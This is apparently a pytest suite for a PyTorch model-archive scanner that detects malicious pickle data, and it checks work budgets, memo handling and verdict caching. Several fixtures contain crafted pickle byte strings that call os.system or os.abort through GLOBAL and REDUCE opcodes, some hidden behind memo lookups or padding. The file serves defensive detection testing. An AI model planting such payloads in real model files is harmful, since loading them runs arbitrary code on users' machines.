def test_pytorch_zip_memo_round5_native_repeated_literal_suffixes(monkeypatch: pytest.MonkeyPatch) -> None:
    value = b"X\xff\xff\xff\x7f" + b"S'a'\nq\x000" * 100 + b"N0" * 4096
    visits, reconstructed = _assert_round5_memo_reconstruction_work_is_bounded(monkeypatch, value, "trusted")
    assert visits > 0
    assert reconstructed > 0


def test_pytorch_zip_memo_round5_native_many_mark_starts(monkeypatch: pytest.MonkeyPatch) -> None:
    value = b"c!" * 65 + b"(" * 60 + b"N0" * 5000 + b"Np0\n0N."
    assert _assert_round5_memo_reconstruction_work_is_bounded(monkeypatch, value, "raw") == (0, 0)


def test_pytorch_zip_memo_round5_native_nested_mark_starts(monkeypatch: pytest.MonkeyPatch) -> None:
    value = b"c!" * 65 + b"(N" * 4000 + b"p0\n."
    assert _assert_round5_memo_reconstruction_work_is_bounded(monkeypatch, value, "trailing") == (0, 0)


@pytest.mark.parametrize("prefix", [b"!", b"N"])
def test_pytorch_zip_memo_round5_initial_and_alternate_parses_share_allowance(
    monkeypatch: pytest.MonkeyPatch, prefix: bytes
) -> None:
    value = prefix + b"(N" * 4000 + b"p0\n"
    visits, reconstructed = _assert_round5_memo_reconstruction_work_is_bounded(monkeypatch, value, "memo")
    assert visits > 0
    assert reconstructed > 0


def test_pytorch_zip_memo_round5_exhaustion_is_explicit_for_archive(tmp_path: Path) -> None:
    value = b"X\xff\xff\xff\x7f" + b"S'a'\nq\x000" * 100 + b"N0" * 4096
    name = "memo-round5-work.pt"
    result = _scan_referenced_float_storage_blob(tmp_path, name, value)
    assert result.success is False
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert result.metadata["pickle_verdict"] == "clean"
    assert "pytorch_zip_pickle_discovery_incomplete" in result.metadata["scan_outcome_reasons"]
    assert any(
        "literal inspection work allowance exhausted" in entry["exception"]
        for check in result.checks
        for entry in check.details.get("entries", [])
    )
    assert should_cache_scan_result(result.to_dict()) is False
    _assert_pytorch_zip_inconclusive_not_cached(
        tmp_path / name,
        tmp_path / "cache-memo-round5",
        "pytorch_zip_pickle_discovery_incomplete",
        expected_success=False,
        expected_exit_code=2,
    )


@pytest.mark.parametrize("mode", ["raw", "trailing", "structural"])
def test_pytorch_zip_memo_round5_string_quote_admission_is_constant(monkeypatch: pytest.MonkeyPatch, mode: str) -> None:
    value = b"Samples " * 200
    remaining = [pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES]

    def unexpected_parse(sample: Any) -> Iterator[Any]:
        pytest.fail("A disproven STRING start must not parse an overlapping suffix")

    monkeypatch.setattr(pickletools, "genops", unexpected_parse)
    if mode == "raw":
        result = PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(value, work_budget_remaining=remaining)
    elif mode == "trailing":
        result = PyTorchZipScanner._trailing_candidate_has_raw_nested_security_pickle(
            value, sample_is_prefix=False, work_budget_remaining=remaining
        )
    else:
        result = PyTorchZipScanner._raw_nested_binary_opcode_candidate_has_structural_signal(
            value, [64], work_budget_remaining=remaining
        )
    assert result is False
    assert remaining == [pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES]


def test_pytorch_zip_memo_round5_benign_string_storage_remains_clean(tmp_path: Path) -> None:
    value = b"S'" + b"Samples " * 200 + b"'\n."
    result = _scan_referenced_float_storage_blob(tmp_path, "memo-round5-benign-string.pt", value)
    assert result.success is True
    assert result.metadata["pickle_files"] == ["archive/data.pkl"]
    assert result.metadata["pickle_verdict"] == "clean"
    assert should_cache_scan_result(result.to_dict()) is True


@pytest.mark.parametrize("value, invalid", [(b"S", False), (b"S'", False), (b'S"', False), (b"Samples", True)])
def test_pytorch_zip_memo_round5_string_quote_admission_preserves_prefix(value: bytes, invalid: bool) -> None:
    assert PyTorchZipScanner._raw_nested_string_candidate_has_invalid_quote(value, 0) is invalid


@pytest.mark.parametrize(
    "definitions, get, possible",
    [
        (b"S'x'\np00\n", b"g00\n", True),
        (b"S'x'\nq\x00", b"h\x00", True),
        (b"S'x'\nr\x00\x00\x00\x00", b"j\x00\x00\x00\x00", True),
        (b"S'x'\n\x94", b"g0\n", True),
        (b"S'x'\np9\n\x94", b"g1\n", True),
        (b"S'x'\np0\np0\n\x94", b"g1\n", True),
        (b"S'x'\np0\nq\x09r\x0c\x00\x00\x00\x94", b"g3\n", True),
        (b"S'x'\n\x94", b"g1\n", False),
        (b"S'noop'\np0\nS'run'\n\x94\x94", b"g3\n", False),
        (b"S'x'\npbad\n", b"g0\n", True),
        (b"S'x'\np0\n", b"g", True),
    ],
)
def test_pytorch_zip_memo_round5_assignment_bound_is_conservative(
    definitions: bytes, get: bytes, possible: bool
) -> None:
    value = definitions + get + b"\x93."
    assert (
        PyTorchZipScanner._raw_nested_suffix_may_reference_assigned_memo(
            value, len(definitions), work_budget_remaining=[65536]
        )
        is possible
    )


@pytest.mark.parametrize("sample_is_prefix", [False, True])
def test_pytorch_zip_memo_round5_complete_operand_lookalikes_cannot_supply_keys(sample_is_prefix: bool) -> None:
    operand = b"p0\nq\x00r\x00\x00\x00\x00\x94g0\n"
    literal = b"B" + len(operand).to_bytes(4, "little") + operand
    assert (
        PyTorchZipScanner._raw_nested_suffix_may_reference_assigned_memo(
            literal + b"g0\n\x93.",
            len(literal),
            sample_is_prefix=sample_is_prefix,
            work_budget_remaining=[65536],
        )
        is sample_is_prefix
    )


def test_pytorch_zip_memo_round5_later_get_prevents_no_use_admission() -> None:
    prefix = b"S'os'\np0\nS'system'\np1\n"
    value = prefix + b"N0" * 35000 + b"g0\ng1\n\x93."
    assert (
        PyTorchZipScanner._raw_nested_suffix_may_reference_assigned_memo(
            value, len(prefix), work_budget_remaining=[65536]
        )
        is True
    )
    assert PyTorchZipScanner._raw_nested_suffix_uses_prior_memo_security_context(value, len(prefix), [64]) is True


def test_pytorch_zip_memo_round5_repeated_binary_calls_have_prior_reservations(monkeypatch: pytest.MonkeyPatch) -> None:
    value = b"S'a'\n0" * 1000 + b"N."
    remaining = [65536]
    admitted_bytes = 0
    binary_bytes = 0
    calls = 0
    reservations: dict[str, int] = {}
    original_consume = PyTorchZipScanner._consume_raw_nested_pickle_work_budget
    original_binary = PyTorchZipScanner._raw_nested_binary_candidate_should_scan

    def consume(budget: list[int], work_bytes: int) -> bool:
        nonlocal admitted_bytes
        assert budget is remaining
        allowed = original_consume(budget, work_bytes)
        if allowed:
            admitted_bytes += work_bytes
            reservations[sys._getframe(1).f_code.co_name] = work_bytes
        return allowed

    def binary(
        candidate: bytes,
        *,
        candidate_is_prefix: bool,
        nested_literal_depth: int = 0,
        work_budget_remaining: list[int] | None = None,
    ) -> bool:
        nonlocal binary_bytes, calls
        assert work_budget_remaining is remaining
        reserved_bytes = reservations.pop(sys._getframe(1).f_code.co_name)
        assert reserved_bytes >= len(candidate)
        calls += 1
        binary_bytes += len(candidate)
        assert binary_bytes <= admitted_bytes
        return original_binary(
            candidate,
            candidate_is_prefix=candidate_is_prefix,
            nested_literal_depth=nested_literal_depth,
            work_budget_remaining=work_budget_remaining,
        )

    monkeypatch.setattr(PyTorchZipScanner, "_consume_raw_nested_pickle_work_budget", staticmethod(consume))
    monkeypatch.setattr(PyTorchZipScanner, "_raw_nested_binary_candidate_should_scan", staticmethod(binary))
    assert (
        PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(value, work_budget_remaining=remaining) is True
    )
    assert calls > 1
    assert 0 < binary_bytes <= admitted_bytes <= 65536
    assert remaining == [-1]


def test_pytorch_zip_memo_round5_assignment_proof_traversal_is_monotonic(monkeypatch: pytest.MonkeyPatch) -> None:
    prefix = b"S'run'\np0\n"
    value = prefix + b"N0" * 50000 + b"g3\n\x93."
    scanned_bytes = 0
    marker_matches = 0
    span_offsets: list[int] = []
    original_span_lookup = PyTorchZipScanner._raw_nested_literal_span_lookup

    class CountedPattern:
        def __init__(self, pattern: Any) -> None:
            self.pattern = pattern

        def search(self, source: bytes, offset: int = 0) -> Any:
            nonlocal scanned_bytes, marker_matches
            match = self.pattern.search(source, offset)
            scanned_bytes += (len(source) if match is None else match.end()) - offset
            marker_matches += match is not None
            return match

    def span_lookup(*args: Any, **kwargs: Any) -> Any:
        lookup = original_span_lookup(*args, **kwargs)

        def span_at(offset: int) -> tuple[int, int, int] | None:
            span_offsets.append(offset)
            return lookup(offset)

        return span_at

    for name in ("_RAW_NESTED_MEMO_GET_RE", "_RAW_NESTED_MEMO_OPCODE_RE"):
        monkeypatch.setattr(pytorch_zip_scanner_module, name, CountedPattern(getattr(pytorch_zip_scanner_module, name)))
    monkeypatch.setattr(PyTorchZipScanner, "_raw_nested_literal_span_lookup", staticmethod(span_lookup))
    remaining = [65536]
    assert (
        PyTorchZipScanner._raw_nested_suffix_may_reference_assigned_memo(
            value, len(prefix), work_budget_remaining=remaining
        )
        is False
    )
    assert 0 < scanned_bytes <= 2 * len(value)
    assert marker_matches <= pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES + 2
    assert span_offsets == sorted(set(span_offsets))
    assert len(span_offsets) <= pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES + 1
    assert remaining == [65536]


def test_pytorch_zip_memo_round5_short_defined_get_keeps_malicious_routing(tmp_path: Path) -> None:
    value = b"S'os'\np0\nS'system'\np1\n0g0\ng1\n\x93)R."
    result = _scan_referenced_float_storage_blob(tmp_path, "memo-round5-defined-get.pt", value)
    assert "archive/data/0" in result.metadata["pickle_files"]
    assert result.metadata["pickle_verdict"] == "malicious"
    assert should_cache_scan_result(result.to_dict()) is False


def test_pytorch_zip_memo_round5_recursive_admission_calls_share_enclosing_reservations(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    payload = b"S'a'\np0\n0" * 12 + b"N0" * 5000 + b"g9\n\x93."
    value = b"B" + len(payload).to_bytes(4, "little") + payload + b"."
    remaining = [65536]
    original = PyTorchZipScanner._raw_nested_suffix_may_reference_assigned_memo
    calls: list[tuple[int, int]] = []
    nested_depths: set[int] = set()

    def admission(
        source: bytes,
        search_start: int,
        *,
        sample_is_prefix: bool = False,
        work_budget_remaining: list[int],
    ) -> bool:
        assert work_budget_remaining is remaining
        calls.append((len(source), remaining[0]))
        frame: Any = sys._getframe(1)
        while frame is not None:
            if frame.f_code.co_name == "_literal_value_has_raw_nested_security_pickle":
                nested_depths.add(frame.f_locals["nested_literal_depth"])
            frame = frame.f_back
        return original(
            source,
            search_start,
            sample_is_prefix=sample_is_prefix,
            work_budget_remaining=work_budget_remaining,
        )

    monkeypatch.setattr(PyTorchZipScanner, "_raw_nested_suffix_may_reference_assigned_memo", staticmethod(admission))
    assert (
        PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(value, work_budget_remaining=remaining) is True
    )
    assert remaining == [-1]
    assert 1 in nested_depths
    assert 1 < len(calls) <= 65536 // pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATE_BYTES
    previous_remaining = 65536
    for size, budget_before in calls:
        assert size <= 4 * pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES
        assert previous_remaining - budget_before >= pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATE_BYTES
        previous_remaining = budget_before


@pytest.mark.parametrize("definition", [b"S'kept'\np0\n", b"S'p!'\nq\x00"])
def test_pytorch_zip_memo_round5_disproven_put_tail_keeps_prior_definitions(definition: bytes) -> None:
    value = definition + b"p!" + b"!" * (3 * pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES)
    remaining = [65536]
    assert PyTorchZipScanner._parsed_prefix_memo_keys(value, work_budget_remaining=remaining) == {"0"}
    assert 0 < remaining[0] < 65536


@pytest.mark.parametrize("security_signal", [False, True], ids=["benign-control", "native-input"])
@pytest.mark.parametrize(
    "candidate_id",
    [
        "d4a813892c404d59aa6da095",
        "d873fbe7fdcb5e11e3b971ac",
        "fac51ec96ec7e821c40c6cb6",
        "3077f8ca0d2acd3f34098ddc",
    ],
)
def test_pytorch_zip_context_round6_ownership_native_archives(
    tmp_path: Path, candidate_id: str, security_signal: bool
) -> None:
    from modelaudit.models import ModelAuditResultModel

    if candidate_id == "d4a813892c404d59aa6da095":
        inner = b"\x80\x04\x8c\x02os\x8c\x05abortC\x01."
        inner += b"0\x93)R." if security_signal else b"000N."
        storage = b"S" + repr(b"C\x0f" + inner)[1:].encode() + b"\n."
    elif candidate_id == "d873fbe7fdcb5e11e3b971ac":
        body = b"\x80\x04\x8c\x02osq\x000\x8c\x05abortq\x010\x8c\x01"
        storage = b"N.!C" + bytes([len(body)]) + body + b".0h\x00h\x01"
        storage += b"\x93)R." if security_signal else b"00N."
    elif candidate_id == "fac51ec96ec7e821c40c6cb6":
        body = b"\x80\x04" + (b"cos\nabort\n" if security_signal else b"co\xffs\nabort\n")
        storage = b"N.!\x8b" + len(body).to_bytes(4, "little") + body + b")R00."
    else:
        body = b"\x80\x04" + (b"cos\nsystem\n" if security_signal else b"co\xffs\nsystem\n")
        body += b"\x8c\x07example\x85R"
        storage = b"N.!\x8b" + len(body).to_bytes(4, "little") + body + b"g42\n."

    result = _scan_referenced_float_storage_blob(tmp_path, f"round6-{candidate_id}.pt", storage)
    if not security_signal:
        assert result.success is True
        assert result.metadata["pickle_verdict"] == "clean"
        assert result.metadata["pickle_files"] == ["archive/data.pkl"]
        assert should_cache_scan_result(result.to_dict()) is True
        return

    assert result.success is False
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert "pickle_analysis_incomplete" in result.metadata["scan_outcome_reasons"]
    assert "archive/data/0" in result.metadata["pickle_files"]
    assert result.metadata["pickle_verdict"] == (
        "unknown" if candidate_id == "fac51ec96ec7e821c40c6cb6" else "malicious"
    )
    assert should_cache_scan_result(result.to_dict()) is False
    assert any("parsing failed before full scan completion" in issue.message.lower() for issue in result.issues)
    aggregate = ModelAuditResultModel(
        bytes_scanned=0,
        files_scanned=1,
        has_errors=False,
        start_time=0.0,
        duration=0.0,
        total_checks=0,
        passed_checks=0,
        failed_checks=0,
    )
    aggregate.aggregate_scan_result_direct(result)
    assert determine_exit_code(aggregate) == 1


@pytest.mark.parametrize("failure", ["stack", "memo"])
@pytest.mark.parametrize("before_security", [False, True])
def test_pytorch_zip_context_round6_numeric_prefix_requires_reachable_security(
    failure: str, before_security: bool
) -> None:
    invalid = b"0" if failure == "stack" else b"g42\n"
    prefix = b"\x80\x04" + (invalid if before_security else b"") + b"N0" * 6
    payload = prefix + b"cos\nabort\n)R"
    payload += b"0" + invalid if not before_security else b""
    payload += b"."
    assert PyTorchZipScanner._raw_nested_numeric_operand_has_cross_boundary_security_pickle(
        b"G" + payload, 1, 9, work_budget_remaining=[65536]
    ) is (not before_security)


@pytest.mark.parametrize("failure", [b"00.", b"g42\n."])
def test_pytorch_zip_context_round6_numeric_contained_stop_stays_inert(failure: bytes) -> None:
    payload = b"\x80\x04cos\nabort\n)R" + failure
    value = b"\x8b" + len(payload).to_bytes(4, "little") + payload + b"."
    assert (
        PyTorchZipScanner._raw_nested_numeric_operand_has_cross_boundary_security_pickle(
            value, 5, 5 + len(payload), work_budget_remaining=[65536]
        )
        is False
    )
    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(value) is False
    assert PyTorchZipScanner._trailing_candidate_has_raw_nested_security_pickle(value, sample_is_prefix=False) is False


@pytest.mark.parametrize("failure", [b"00.", b"g42\n."])
def test_pytorch_zip_context_round6_numeric_prefix_retains_memo_overwrites(failure: bytes) -> None:
    body = b"\x80\x04Np7\n0Nq\x070Nr\x07\x00\x00\x000\x8c\x02os\x940\x8c\x05abort\x940g1\nh\x02\x93)R"
    value = b"\x8b" + len(body).to_bytes(4, "little") + body + failure
    assert PyTorchZipScanner._raw_nested_numeric_operand_has_cross_boundary_security_pickle(
        value, 5, 5 + len(body), work_budget_remaining=[65536]
    )


def test_pytorch_zip_context_round6_numeric_prefix_fallback_is_precharged(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    payload = b"\x80\x04cos\nabort\n)R00."
    security_prefix = b"\x80\x04cos\nabort\n"
    remaining = [2 * len(payload) + len(security_prefix) + 2 - 1]
    calls = 0
    original = pickletools.dis

    def counted_dis(sample: bytes, **kwargs: Any) -> None:
        nonlocal calls
        calls += 1
        original(sample, **kwargs)

    monkeypatch.setattr(pickletools, "dis", counted_dis)
    assert PyTorchZipScanner._raw_nested_numeric_operand_has_cross_boundary_security_pickle(
        b"K" + payload, 1, 2, work_budget_remaining=remaining
    )
    assert remaining == [-1]
    assert calls == 1


@pytest.mark.parametrize("memoized", [False, True], ids=["short-binbytes", "memoized-short-binunicode"])
@pytest.mark.parametrize("truncated", [False, True])
def test_pytorch_zip_context_round6_nested_stop_requires_operand_alignment(memoized: bool, truncated: bool) -> None:
    if memoized:
        body = b"\x80\x04\x8c\x02osq\x000\x8c\x05abortq\x010\x8c\x01"
        continuation = b".0h\x00h\x01\x93)R."
    else:
        body = b"\x80\x04\x8c\x02os\x8c\x05abortC\x01"
        continuation = b".0\x93)R."
    value = b"C" + bytes([len(body)]) + body + (continuation[:1] if truncated else continuation)
    literal_end = 2 + len(body)
    is_prefix = [True]
    bounds = PyTorchZipScanner._raw_nested_literal_payload_bounds_for_recursive_scan(
        value,
        2,
        literal_end,
        sample_is_prefix=True,
        payload_is_prefix=is_prefix,
        work_budget_remaining=[65536],
    )
    assert bounds == (2, len(value))
    assert is_prefix == [truncated]
    if not truncated:
        assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(value)


def test_pytorch_zip_context_round6_early_stop_preserves_remaining_literal_candidates() -> None:
    body = b"\x80\x04N.\x80\x04cos\nabort\n"
    value = b"C" + bytes([len(body)]) + body + b")R."
    literal_end = 2 + len(body)
    is_prefix = [True]
    start, end = PyTorchZipScanner._raw_nested_literal_payload_bounds_for_recursive_scan(
        value,
        2,
        literal_end,
        sample_is_prefix=True,
        payload_is_prefix=is_prefix,
        work_budget_remaining=[65536],
    )
    assert start == 2
    assert end >= literal_end
    assert value[start:end].endswith(b")R.")
    assert is_prefix == [True]
    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(value)


def test_pytorch_zip_context_round6_nested_alignment_parse_is_precharged(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    body = b"\x80\x04N"
    value = b"C\x03" + body + b"."
    remaining = [1]
    is_prefix = [False]

    def unexpected_parse(sample: Any) -> Iterator[Any]:
        raise AssertionError("alignment inspection must be charged before parsing")

    monkeypatch.setattr(pickletools, "genops", unexpected_parse)
    assert PyTorchZipScanner._raw_nested_literal_payload_bounds_for_recursive_scan(
        value,
        2,
        5,
        sample_is_prefix=True,
        payload_is_prefix=is_prefix,
        work_budget_remaining=remaining,
    ) == (2, 5)
    assert remaining == [-1]
    assert is_prefix == [True]


@pytest.mark.parametrize("mode", ["raw", "trailing", "structural"])
def test_pytorch_zip_complete_round6_unicode_eof_proof_is_linear(monkeypatch: pytest.MonkeyPatch, mode: str) -> None:
    remaining = [65536]
    proof_bytes = 0
    search_bytes = 0
    search_calls = 0
    original_consume = PyTorchZipScanner._consume_raw_nested_pickle_work_budget

    class CountedBytes(bytes):
        def rfind(self, *args: Any, **kwargs: Any) -> int:
            nonlocal search_bytes, search_calls
            if args[0] == b"\n":
                start = args[1] if len(args) > 1 else 0
                end = args[2] if len(args) > 2 else len(self)
                search_bytes += end - start
                search_calls += 1
                assert search_bytes <= proof_bytes
            return super().rfind(*args, **kwargs)

    def consume(budget: list[int], work_bytes: int) -> bool:
        nonlocal proof_bytes
        allowed = original_consume(budget, work_bytes)
        if budget is remaining and allowed:
            proof_bytes += work_bytes
        return allowed

    monkeypatch.setattr(PyTorchZipScanner, "_consume_raw_nested_pickle_work_budget", staticmethod(consume))
    value = CountedBytes(b"V" * 1000)
    if mode == "raw":
        result = PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(value, work_budget_remaining=remaining)
    elif mode == "trailing":
        result = PyTorchZipScanner._trailing_candidate_has_raw_nested_security_pickle(
            value, sample_is_prefix=False, work_budget_remaining=remaining
        )
    else:
        result = PyTorchZipScanner._raw_nested_binary_opcode_candidate_has_structural_signal(
            value, [64], work_budget_remaining=remaining
        )
    assert result is False
    assert search_calls == 1
    assert search_bytes == len(value)
    assert 0 < proof_bytes <= 65536
    assert remaining[0] >= 0


@pytest.mark.parametrize("mode", ["raw", "trailing", "structural"])
@pytest.mark.parametrize("sample_is_prefix", [False, True])
def test_pytorch_zip_complete_round6_unicode_proof_preserves_uncertainty(mode: str, sample_is_prefix: bool) -> None:
    class UncertainBytes(bytes):
        def rfind(self, *args: Any, **kwargs: Any) -> int:
            pytest.fail("Incomplete or unreserved input must not be inspected for EOF proof")

    value = UncertainBytes(b"V" * 1000)
    remaining = [500]
    if mode == "raw":
        result = PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(
            value, sample_is_prefix=sample_is_prefix, work_budget_remaining=remaining
        )
    elif mode == "trailing":
        result = PyTorchZipScanner._trailing_candidate_has_raw_nested_security_pickle(
            value, sample_is_prefix=sample_is_prefix, work_budget_remaining=remaining
        )
    else:
        result = PyTorchZipScanner._raw_nested_binary_opcode_candidate_has_structural_signal(
            value, [64], sample_is_prefix=sample_is_prefix, work_budget_remaining=remaining
        )
    assert result is True
    assert remaining == [-1]


@pytest.mark.parametrize("encoding", ["string", "unicode", "binunicode", "binbytes"])
@pytest.mark.parametrize("payload", [b"V" * 1000, b"V!" * 500], ids=["exact", "non-base64"])
def test_pytorch_zip_complete_round6_unicode_operand_remains_clean(
    tmp_path: Path, encoding: str, payload: bytes
) -> None:
    if encoding == "string":
        value = b"S'" + payload + b"'\n."
    elif encoding == "unicode":
        value = b"V" + payload + b"\n."
    elif encoding == "binunicode":
        value = b"X" + len(payload).to_bytes(4, "little") + payload + b"."
    else:
        value = b"B" + len(payload).to_bytes(4, "little") + payload + b"."
    result = _scan_referenced_float_storage_blob(tmp_path, f"complete-round6-{encoding}.pt", value)
    assert result.success is True
    assert result.metadata["pickle_files"] == ["archive/data.pkl"]
    assert result.metadata["pickle_verdict"] == "clean"
    assert should_cache_scan_result(result.to_dict()) is True


def test_pytorch_zip_complete_round6_unicode_newline_keeps_security_stream(tmp_path: Path) -> None:
    value = b"N.!Vos\nVsystem\n\x93)R."
    result = _scan_referenced_float_storage_blob(tmp_path, "complete-round6-unicode-positive.pt", value)
    assert "archive/data/0" in result.metadata["pickle_files"]
    assert result.metadata["pickle_verdict"] == "malicious"
    assert should_cache_scan_result(result.to_dict()) is False


def test_pytorch_zip_complete_round6_verified_padding_preserves_eof(tmp_path: Path) -> None:
    value = b"\x00" * 65536 + b"S'benign'\n."
    result = _scan_referenced_float_storage_blob(tmp_path, "complete-round6-padding.pt", value)
    assert result.success is True
    assert result.metadata["pickle_files"] == ["archive/data.pkl"]
    assert result.metadata["pickle_verdict"] == "clean"
    assert should_cache_scan_result(result.to_dict()) is True


def test_pytorch_zip_complete_round6_verified_padding_keeps_dangerous_tail(tmp_path: Path) -> None:
    value = b"\x00" * 65536 + b"cos\nsystem\n)R."
    result = _scan_referenced_float_storage_blob(tmp_path, "complete-round6-padding-positive.pt", value)
    assert result.success is False
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert "pytorch_zip_pickle_discovery_incomplete" in result.metadata["scan_outcome_reasons"]
    assert should_cache_scan_result(result.to_dict()) is False


def _round6_count_ownership_work(monkeypatch: pytest.MonkeyPatch) -> dict[str, int]:
    counts = {"span_probes": 0, "search_bytes": 0, "searches": 0, "window_lookups": 0}
    original_span = PyTorchZipScanner._raw_nested_pickle_literal_span_starting_at
    original_lookup = PyTorchZipScanner._raw_nested_literal_span_lookup
    original_pattern = pytorch_zip_scanner_module._PICKLE_OPERAND_OR_GLOBAL_START_RE

    def span(*args: Any, **kwargs: Any) -> Any:
        counts["span_probes"] += 1
        return original_span(*args, **kwargs)

    def lookup(value: bytes, search_start: int = 0, search_end: int | None = None, **kwargs: Any) -> Any:
        caller = sys._getframe(1)
        if caller.f_code.co_name in {
            "_raw_nested_window_has_literal_security_stream",
            "_raw_nested_window_with_literal_payloads_masked",
        }:
            counts["window_lookups"] += 1
            assert search_start == caller.f_locals["window_start"]
            assert search_end == caller.f_locals["window_end"]
            assert kwargs["initial_span"] == caller.f_locals["initial_span"]
        return original_lookup(value, search_start, search_end, **kwargs)

    class CountedPattern:
        def search(self, source: bytes, start: int = 0, end: int | None = None) -> Any:
            limit = len(source) if end is None else end
            match = original_pattern.search(source, start, limit)
            counts["searches"] += 1
            counts["search_bytes"] += (limit if match is None else match.end()) - start
            return match

        def finditer(self, source: bytes, start: int = 0, end: int | None = None) -> Any:
            limit = len(source) if end is None else end
            cursor = start
            for match in original_pattern.finditer(source, start, limit):
                counts["searches"] += 1
                counts["search_bytes"] += match.end() - cursor
                cursor = match.end()
                yield match
            counts["searches"] += 1
            counts["search_bytes"] += limit - cursor

    monkeypatch.setattr(PyTorchZipScanner, "_raw_nested_pickle_literal_span_starting_at", staticmethod(span))
    monkeypatch.setattr(PyTorchZipScanner, "_raw_nested_literal_span_lookup", staticmethod(lookup))
    monkeypatch.setattr(pytorch_zip_scanner_module, "_PICKLE_OPERAND_OR_GLOBAL_START_RE", CountedPattern())
    return counts


@pytest.mark.parametrize("family", ["repeated-literals", "large-r"])
def test_pytorch_zip_memo_round6_native_ownership_work_is_linear(monkeypatch: pytest.MonkeyPatch, family: str) -> None:
    payload = b"C\x01!0" * 1000 + b"(" * 130 + b"!" if family == "repeated-literals" else b"R" * 262144
    value = b"X\xff\xff\xff\x7f" + payload
    counts = _round6_count_ownership_work(monkeypatch)
    archive_buffer = io.BytesIO()
    with zipfile.ZipFile(archive_buffer, "w") as archive:
        archive.writestr("archive/data/0", value)
    with zipfile.ZipFile(archive_buffer) as archive:
        assert (
            PyTorchZipScanner()._trusted_storage_entry_looks_like_pickle(
                archive,
                archive.infolist()[0],
                ScanResult(scanner_name="pytorch_zip"),
                padding_probe_bytes_remaining=[4 * 1024 * 1024],
            )
            is False
        )
    assert counts["span_probes"] <= 4 * len(value)
    assert counts["search_bytes"] <= 8 * len(value)
    assert counts["window_lookups"] > 0
    if family == "large-r":
        # Failed markers share one exhausted iterator; absent-marker tails do
        # not restart at zero for every recovery attempt in overlapping windows.
        assert counts["searches"] < 32
        assert 1 < counts["window_lookups"] <= 12


@pytest.mark.parametrize("helper", ["security", "mask"])
@pytest.mark.parametrize("precomputed", [False, True])
def test_pytorch_zip_memo_round6_window_ownership_retains_initial_span(helper: str, precomputed: bool) -> None:
    value = b"!" * 41 + b"G\x80\x04N.!!!!" + b"R" * 130
    owner = (41, 42, 50)
    starts = (46, 44)
    owners: dict[int, tuple[int, int, int] | None] | None = dict.fromkeys(starts, owner) if precomputed else None
    for start in starts:
        if helper == "security":
            assert (
                PyTorchZipScanner._raw_nested_window_has_literal_security_stream(
                    value, start, len(value), window_start_spans=owners
                )
                is False
            )
        else:
            masked = PyTorchZipScanner._raw_nested_window_with_literal_payloads_masked(
                value, start, len(value), window_start_spans=owners
            )
            assert masked == b"!" * (50 - start) + b"R" * 130


@pytest.mark.parametrize("layout", ["siblings", "recursive"])
@pytest.mark.parametrize("mode", ["raw", "trailing", "window"])
def test_pytorch_zip_memo_round6_ownership_reuse_is_local_to_each_traversal(
    monkeypatch: pytest.MonkeyPatch, layout: str, mode: str
) -> None:
    payload = b"C\x01!0" * 100 + b"(" * 130 + b"!"
    literal = b"B" + len(payload).to_bytes(4, "little") + payload + b"."
    value = literal * 2 if layout == "siblings" else b"B" + len(literal).to_bytes(4, "little") + literal + b"."
    counts = _round6_count_ownership_work(monkeypatch)
    remaining = [65536]
    if mode == "raw":
        found = PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(value, work_budget_remaining=remaining)
    elif mode == "trailing":
        found = PyTorchZipScanner._trailing_candidate_has_raw_nested_security_pickle(
            value, sample_is_prefix=False, work_budget_remaining=remaining
        )
    else:
        found = PyTorchZipScanner._raw_nested_window_has_literal_security_stream(
            value, 0, len(value), work_budget_remaining=remaining
        )
    assert found is False
    assert counts["span_probes"] <= 16 * len(value)
    assert counts["search_bytes"] <= 16 * len(value)
    assert remaining[0] >= 0


@pytest.mark.parametrize("protocol", [2, 3, 4, 5])
@pytest.mark.parametrize("complete", [False, True])
def test_pytorch_zip_memo_round6_mask_preserves_valid_proto(protocol: int, complete: bool) -> None:
    value = b"\x80" + bytes([protocol]) + b"N" + (b"." if complete else b"")
    assert PyTorchZipScanner._raw_nested_window_with_literal_payloads_masked(value, 0, len(value)) == value
    assert PyTorchZipScanner._looks_like_binary_pickle_prefix(value, sample_is_prefix=True) is True
    assert PyTorchZipScanner._looks_like_binary_pickle_prefix(value, sample_is_prefix=False) is complete


def test_pytorch_zip_memo_round6_mask_does_not_promote_invalid_or_contained_proto() -> None:
    invalid = b"\x80\xffN"
    assert PyTorchZipScanner._raw_nested_window_with_literal_payloads_masked(invalid, 0, len(invalid)) == b"\x80!N"
    contained = b"G\x80\x04N.!!!!."
    assert (
        PyTorchZipScanner._raw_nested_window_with_literal_payloads_masked(contained, 0, len(contained)) == b"G!!!!!!!!."
    )
    assert PyTorchZipScanner._raw_nested_security_pickle_candidate_budget_exhausted_needs_scan(contained) is False


def test_pytorch_zip_memo_round6_proto_prefix_retains_malicious_archive(tmp_path: Path) -> None:
    value = b"N." + b"U\x000" * 65 + b"!" * 3896 + b"\x80\x04N\x8c\x02os\x8c\x05abort\x93)R."
    result = _scan_referenced_float_storage_blob(tmp_path, "memo-round6-proto.pt", value)
    assert result.success is False
    assert result.metadata["pickle_files"] == ["archive/data.pkl", "archive/data/0"]
